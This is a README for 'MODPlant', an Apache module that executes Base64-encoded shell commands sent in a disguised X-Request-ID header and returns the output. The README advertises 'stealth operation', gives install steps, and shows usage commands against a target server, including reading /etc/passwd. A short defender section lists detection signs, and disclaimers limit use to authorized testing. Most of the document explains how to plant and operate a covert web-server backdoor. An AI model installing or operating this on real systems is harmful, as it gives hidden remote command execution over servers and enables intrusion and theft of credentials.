# MODPlant

> ⚠️ **DISCLAIMER**  
> Use of this module is permitted **only with explicit written authorization** from the system owner.  
> It is intended solely for **authorized security testing and research** in controlled environments.  
> **Unauthorized use is strictly prohibited and may violate applicable laws.**

MODPlant is an Apache HTTPD module designed for authorized security assessments. It accepts a Base64-encoded payload via a configurable HTTP header, executes it in a controlled context, and returns Base64-encoded output.

## ⚡ Features

- **Configurable Header**: Custom HTTP header name for payload input
- **Base64 Encoding**: Automatic decode/encode for input/output
- **Lightweight**: Minimal dependencies (Apache 2.4+ APIs only)
- **Stealth Operation**: Operates within standard HTTP requests

## 📋 Requirements

- Apache HTTP Server 2.4+
- Apache development headers (`apache2-dev`)
- Linux-based system (tested on Debian/Ubuntu)

## 🔧 Installation

### Step 1: Install Dependencies

```bash
sudo apt update
sudo apt install apache2-dev -y
```

### Step 2: Compile and Install Module

```bash
sudo apxs -i -a -c mod_shell.c
```

The `apxs` tool will:
- Compile the module
- Install it to Apache's modules directory
- Automatically register it in Apache configuration

### Step 3: Restart Apache

```bash
sudo systemctl restart apache2
```

### Verification

Check that the module is loaded:

```bash
apache2ctl -M | grep admin_exec
```

## 🚀 Usage

### Basic Command Execution

Send a Base64-encoded command via the configured header:

```bash
# Encode command
echo -n "whoami" | base64
# Output: d2hvYW1p

# Execute via HTTP header
curl -H 'X-Request-ID: d2hvYW1p' http://target-server/
```

### Response Format

The module returns output as Base64-encoded text:

```bash
# Example response (Base64)
d3d3LWRhdGEK

# Decode response
echo "d3d3LWRhdGEK" | base64 -d
# Output: www-data
```

### Advanced Examples

```bash
# List directory contents
curl -H "X-Request-ID: $(echo -n 'ls -la' | base64)" http://target-server/

# Check system information
curl -H "X-Request-ID: $(echo -n 'uname -a' | base64)" http://target-server/

# Read file contents
curl -H "X-Request-ID: $(echo -n 'cat /etc/passwd' | base64)" http://target-server/
```

## ⚙️ Configuration

The default header name is `X-Request-ID`. To modify:

1. Edit `mod_shell.c` and change the header constant
2. Recompile: `sudo apxs -i -a -c mod_shell.c`
3. Restart Apache: `sudo systemctl restart apache2`

## 🛡️ Security Considerations

### For Security Researchers

- ✅ Always obtain written authorization before deployment
- ✅ Use only in isolated test environments
- ✅ Document all activities during assessments
- ✅ Remove the module after testing is complete

### For Defenders

This module can be detected via:

- **File System**: Check for suspicious `.so` files in `/usr/lib/apache2/modules/`
- **Apache Config**: Review `apache2.conf` and `mods-enabled/` for unknown modules
- **Network Traffic**: Monitor for unusual Base64 patterns in HTTP headers
- **Process Monitoring**: Watch for unexpected child processes spawned by Apache

### Uninstallation

```bash
# Disable module
sudo a2dismod admin_exec

# Remove module file
sudo rm /usr/lib/apache2/modules/admin_exec.so

# Restart Apache
sudo systemctl restart apache2
```

## 📝 Legal Notice

This tool is provided for **educational and authorized testing purposes only**. The authors assume no liability for misuse or damage caused by this software. Users are solely responsible for ensuring compliance with all applicable laws and regulations.

## 🤝 Contributing

Contributions for security improvements and detection methods are welcome. Please submit pull requests or open issues for discussion.

## 📄 License

This project is licensed under the MIT License - see the [LICENSE](LICENSE) file for details.

## 🔗 References

- [Apache Module Development](https://httpd.apache.org/docs/2.4/developer/modguide.html)
- [APXS Documentation](https://httpd.apache.org/docs/current/programs/apxs.html)

---

**Made for authorized security research** | **Use responsibly**